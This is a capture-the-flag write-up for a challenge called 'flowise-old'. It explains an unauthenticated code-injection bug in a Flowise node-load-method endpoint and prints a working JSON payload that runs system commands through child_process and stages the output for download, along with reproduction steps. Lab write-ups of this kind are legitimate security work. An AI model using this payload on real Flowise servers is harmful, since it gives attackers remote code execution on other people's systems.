# flowise-old: result

Status: **SOLVED, local and remote.**

```
flag{flowise_old_973a09567e}
```

Submitted with `scripts/ycc.py submit flowise-old`, verdict `goodFlag` / "The flag is correct."
A second submit of the same flag answers `badAlreadySolvedChallenge`. Instance stopped after the
run.

The instancer was down for a while for every challenge in the event ("Failed to start instance"),
then the create call landed and the instance came up at
`flowise-old-31d22f5dde1a.challs.yccyber.club`. The remote replay took one POST and one GET.
Transcripts: `work/evidence.txt` (local, with the negative controls) and
`work/evidence-remote.txt` (remote).

## The bug

`POST /api/v1/node-load-method/customMCP` runs an attacker string as JavaScript in the main
realm of the Flowise server.

```
routes/node-load-methods/index.js        router.post('/:nodeName', nodesController.getSingleNodeAsyncOptions)
controllers/nodes/index.js               getSingleNodeAsyncOptions -> nodesService.getSingleNodeAsyncOptions(nodeName, body)
services/nodes/index.js                  resolves the node from the pool, finds body.loadMethod, calls it with nodeData = {inputs: body.inputs}
flowise-components .../tools/MCP/CustomMCP/CustomMCP.js
                                         getTools(nodeData) -> mcpServerConfig -> convertToValidJSONString()
                                         convertToValidJSONString: Function('return ' + inputString)()
```

`Function('return ' + s)()` is the sink (the same class as CVE-2025-59528). The string is the
`inputs.mcpServerConfig` field, so any JavaScript expression is evaluated with full Node
privileges, no sandbox. `loadMethod` `listActions` reaches it. The route needs no API key in this
build because the kit replaces the JWT middleware with a pass-through (`this.app.use((req,res,next)=>next())`).

## Exploit

Request body (`payloads/flowise-old-node-load-method.json`):

```json
{
  "loadMethod": "listActions",
  "inputs": {
    "mcpServerConfig": "(function(){var m=process.mainModule;var p=m.require('child_process');var f=m.require('fs');var o='';try{o=p.execSync('/readflag').toString()}catch(e){o='ERR:'+e.message}f.writeFileSync('/usr/local/lib/node_modules/flowise/node_modules/flowise-ui/build/zz.txt',o);return {}})()"
  }
}
```

`/readflag` runs as the flowise process (root in the pinned image, `USER root` in the kit
Dockerfile, `/readflag` is setuid 4755 anyway). The output is written into the flowise-ui build
directory, which Express serves statically, so the flag comes back over plain HTTP with no
outbound channel from the target:

```
GET /zz.txt
```

One command: `python3 payloads/flowise-old-rce.py http://127.0.0.1:13000`

## Reproduction

```
docker build -t ctf-flowise-old challenges/flowise-old/kit/flowise-old
docker run -d --name flowise-local -p 127.0.0.1:13000:3000 \
  -e CHALLENGE_FLAG='flag{local_test_flowise}' ctf-flowise-old:latest
python3 payloads/flowise-old-rce.py http://127.0.0.1:13000
```

Port 3000 on this Mac is already held by an unrelated node process (an Excalidraw POC listening
on 127.0.0.1:3000), which wins over the container's 0.0.0.0:3000 mapping, so the container is
published on 13000. Full transcript in `work/evidence.txt`.

## Negative controls

- `GET /zz_doesnotexist.txt` returns the SPA `index.html`, not a file. Success must be judged on
  the body, never on the 200.
- The same sink with `(1+1)` answers `[{"label":"No Available Actions",...}]`: the request path is
  the ordinary node-load-method flow, and the eval is silent unless it writes something.
- `POST /api/v1/node-custom-function` (`CustomFunction` node, `return 1+1` -> `2`) is a second
  code path, but it is sandboxed by `@flowiseai/nodevm` (a vm2 fork): `require('fs')`,
  `require('child_process')` and `process` are all refused, string codegen is blocked, and the
  sandbox object exposes no host objects. It reflects its return value, so it is useful for
  arithmetic and useless for the flag. The customMCP sink is the one that escapes the sandbox.

## Kit notes

- The pinned base is `flowiseai/flowise@sha256:05ca5d644efb37fb68d4c9c9e84c7060a965a71b8ae9fb04fb030a0acf930633`,
  `USER root`, `/readflag` setuid 4755, `/flag` root 0400, written by `start.sh` from `$CHALLENGE_FLAG`.
- The challenge text says the flowise process runs unprivileged. It does not: PID 1 is root in the
  image as built, which is why the static-directory write works. If a future run does drop
  privileges, the fallback is to write the flag into `~/.flowise` and read it through an
  application endpoint, or to exfiltrate outbound.
- On this Mac the amd64 image runs under emulation, so PID 1 shows
  `/usr/local/bin/node node --no-opt -r /proc/.p /usr/local/bin/flowise start`. `/proc/.p` is a
  host emulation shim (`process.execArgv.slice(3)`), not part of the challenge.
